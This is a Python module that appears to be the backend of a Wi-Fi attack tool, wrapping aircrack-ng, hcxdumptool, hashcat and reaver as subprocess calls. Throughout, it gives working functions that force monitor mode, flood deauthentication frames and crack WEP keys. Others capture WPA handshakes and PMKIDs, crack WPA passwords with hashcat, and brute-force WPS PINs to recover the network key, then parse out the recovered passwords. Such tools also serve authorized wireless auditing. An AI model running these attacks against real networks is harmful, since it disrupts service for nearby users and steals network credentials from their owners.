"""
Native tool bridge layer.
Wraps aircrack-ng suite, hcxtools, hashcat, reaver as subprocess calls.
Provides unified result parsing so the CLI layer doesn't care about the backend.
"""
import subprocess
import shutil
import os
import re
import time
import signal
import json
from typing import Optional, Iterator
from dataclasses import dataclass, field


@dataclass
class NativeResult:
    success: bool
    stdout: str = ""
    stderr: str = ""
    data: dict = field(default_factory=dict)


# -- Tool availability --------------------------------------------------

def has_tool(name: str) -> bool:
    return shutil.which(name) is not None


def available_tools() -> dict[str, bool]:
    tools = ["aircrack-ng", "airmon-ng", "airodump-ng", "aireplay-ng",
             "hashcat", "hcxdumptool", "hcxpcapngtool", "reaver", "wash"]
    return {t: has_tool(t) for t in tools}


# -- aircrack-ng suite --------------------------------------------------

def airmon_start(iface: str) -> NativeResult:
    """Put interface in monitor mode via airmon-ng."""
    _run(["airmon-ng", "check", "kill"])
    result = _run_raw(["airmon-ng", "start", iface], timeout=15)
    mon_iface = iface + "mon"
    # airmon-ng may rename the interface
    for line in result.stdout.split("\n"):
        m = re.search(r"\(monitor mode enabled.*on\s+(\S+)\)", line, re.I)
        if m:
            mon_iface = m.group(1)
        elif "monitor mode enabled" in line.lower():
            mon_iface = iface + "mon" if iface.endswith("mon") else iface
    return NativeResult(success=True, stdout=result.stdout, data={"mon_iface": mon_iface})


def airmon_stop(iface: str) -> NativeResult:
    result = _run_raw(["airmon-ng", "stop", iface])
    _run(["systemctl", "restart", "NetworkManager"])
    return NativeResult(success=True, stdout=result.stdout)


def airodump_scan(iface: str, channel: str = "", bssid: str = "",
                  write_prefix: str = "", timeout: int = 30) -> NativeResult:
    """Run airodump-ng for scanning/capture."""
    cmd = ["airodump-ng", iface]
    if channel:
        cmd += ["-c", str(channel)]
    if bssid:
        cmd += ["--bssid", bssid]
    if write_prefix:
        cmd += ["-w", write_prefix, "--output-format", "csv"]
    result = _run_raw(cmd, timeout=timeout)
    return NativeResult(success=True, stdout=result.stdout)


def aireplay_deauth(count: int, bssid: str, client: str = "FF:FF:FF:FF:FF:FF",
                    iface: str = "") -> NativeResult:
    """Send deauth packets via aireplay-ng."""
    cmd = ["aireplay-ng", "-0", str(count), "-a", bssid, "-c", client]
    if iface:
        cmd.append(iface)
    result = _run_raw(cmd, timeout=max(5, count * 2))
    return NativeResult(success=True, stdout=result.stdout)


def aircrack_wep(pcap_path: str, bssid: str = "") -> NativeResult:
    """Crack WEP key using aircrack-ng PTW attack."""
    cmd = ["aircrack-ng", pcap_path]
    if bssid:
        cmd += ["-b", bssid]
    result = _run_raw(cmd, timeout=120)
    key = ""
    for line in result.stdout.split("\n"):
        if "KEY FOUND" in line:
            m = re.search(r"\[(.+?)\]", line)
            if m:
                key = m.group(1).strip()
    return NativeResult(
        success=bool(key),
        stdout=result.stdout,
        data={"key": key}
    )


# -- hcxtools -----------------------------------------------------------

def hcxdumptool_capture(iface: str, channel: str = "",
                        bssid: str = "", timeout: int = 60,
                        outfile: str = "capture.pcapng") -> NativeResult:
    """Capture handshakes/PMKID via hcxdumptool."""
    cmd = ["hcxdumptool", "-i", iface, "-o", outfile,
           "--enable_status=3"]
    if channel:
        cmd += ["-c", channel]
    if bssid:
        cmd += ["--filterlist_ap=" + _tmp_filterlist(bssid)]
    result = _run_raw(cmd, timeout=timeout)
    return NativeResult(success=True, stdout=result.stdout)


def hcxpcapngtool_convert(pcapng_path: str, outfile: str = "",
                          essid: str = "") -> NativeResult:
    """Convert pcapng to hashcat 22000 format."""
    out = outfile or pcapng_path.replace(".pcapng", ".hc22000")
    cmd = ["hcxpcapngtool", "-o", out, pcapng_path]
    if essid:
        cmd += ["--essid=" + essid]
    result = _run_raw(cmd, timeout=30)
    # Parse output for hash lines
    hashes = []
    if os.path.exists(out):
        with open(out) as f:
            hashes = [l.strip() for l in f if l.startswith("WPA")]
    return NativeResult(
        success=len(hashes) > 0,
        stdout=result.stdout,
        data={"output_file": out, "num_hashes": len(hashes), "hashes": hashes}
    )


# -- hashcat ------------------------------------------------------------

def hashcat_crack(hash_file: str, wordlist: str = "",
                  rule_file: str = "", mask: str = "",
                  potfile: str = "", timeout: Optional[int] = None) -> NativeResult:
    """Run hashcat for GPU/CPU cracking. Mode 22000 = WPA/WPA2."""
    if not has_tool("hashcat"):
        return NativeResult(success=False, stderr="hashcat not installed")

    cmd = ["hashcat", "-m", "22000", hash_file, "--status", "--status-timer=2"]

    if wordlist:
        cmd.append(wordlist)
    if rule_file:
        cmd += ["-r", rule_file]
    if mask:
        cmd += ["-a", "3", mask]
    if potfile:
        cmd += ["--potfile-path", potfile]
    else:
        cmd.append("--potfile-disable")

    result = _run_raw(cmd, timeout=timeout)
    password = ""
    for line in (result.stdout + result.stderr).split("\n"):
        if "Cracked" in line or "Recovered" in line:
            m = re.search(r":(.+)$", line)
            if m:
                password = m.group(1).strip()
    return NativeResult(
        success=bool(password),
        stdout=result.stdout,
        stderr=result.stderr,
        data={"password": password}
    )


def hashcat_show(hash_file: str) -> NativeResult:
    """Show cracked passwords from hashcat potfile."""
    result = _run_raw(["hashcat", "-m", "22000", hash_file, "--show"], timeout=10)
    passwords = []
    for line in result.stdout.strip().split("\n"):
        if ":" in line:
            parts = line.rsplit(":", 1)
            if len(parts) == 2:
                passwords.append({"hash": parts[0], "password": parts[1]})
    return NativeResult(success=True, data={"passwords": passwords})


# -- reaver / WPS -------------------------------------------------------

def wash_scan(iface: str, timeout: int = 30) -> NativeResult:
    """Scan for WPS-enabled APs via wash."""
    cmd = ["wash", "-i", iface]
    result = _run_raw(cmd, timeout=timeout)
    aps = []
    for line in result.stdout.split("\n"):
        parts = line.split()
        if len(parts) >= 5 and ":" in parts[0]:
            aps.append({
                "bssid": parts[0],
                "channel": parts[1],
                "signal": parts[2] if len(parts) > 2 else "",
                "wps_locked": "Locked" in line,
                "essid": parts[-1] if len(parts) > 4 else ""
            })
    return NativeResult(success=True, data={"wps_aps": aps})


def reaver_attack(iface: str, bssid: str, channel: str = "",
                  pin: str = "", timeout: int = 300) -> NativeResult:
    """WPS PIN brute force via reaver."""
    cmd = ["reaver", "-i", iface, "-b", bssid, "-vv"]
    if channel:
        cmd += ["-c", channel]
    if pin:
        cmd += ["-p", pin]
    result = _run_raw(cmd, timeout=timeout)
    wps_pin = ""
    wpa_psk = ""
    for line in result.stdout.split("\n"):
        if "WPS PIN:" in line:
            m = re.search(r"WPS PIN:\s*'?(\d{8})'?", line)
            if m:
                wps_pin = m.group(1)
        if "WPA PSK:" in line:
            m = re.search(r"WPA PSK:\s*'?(.+?)'?$", line)
            if m:
                wpa_psk = m.group(1).strip()
    return NativeResult(
        success=bool(wps_pin or wpa_psk),
        stdout=result.stdout,
        data={"wps_pin": wps_pin, "wpa_psk": wpa_psk}
    )


# -- Helpers ------------------------------------------------------------

def find_process(name: str) -> Optional[int]:
    """Find PID of a running process by name."""
    try:
        result = subprocess.run(["pgrep", "-f", name], capture_output=True, text=True)
        if result.stdout.strip():
            return int(result.stdout.strip().split("\n")[0])
    except Exception:
        pass
    return None


def kill_process(pid: int):
    try:
        os.kill(pid, signal.SIGTERM)
    except Exception:
        pass


def _run(cmd: list, timeout: int = 30) -> str:
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return p.stdout + p.stderr
    except subprocess.TimeoutExpired:
        return ""
    except Exception:
        return ""


def _run_raw(cmd: list, timeout: Optional[int] = None) -> NativeResult:
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return NativeResult(
            success=p.returncode == 0,
            stdout=p.stdout,
            stderr=p.stderr
        )
    except subprocess.TimeoutExpired:
        return NativeResult(success=False, stdout="", stderr="Timeout")
    except FileNotFoundError:
        return NativeResult(success=False, stderr=f"Tool not found: {cmd[0]}")
    except Exception as e:
        return NativeResult(success=False, stderr=str(e))


def _tmp_filterlist(bssid: str) -> str:
    """Write a temp filter list file for hcxdumptool."""
    import tempfile
    f = tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False)
    f.write(bssid + "\n")
    f.close()
    return f.name
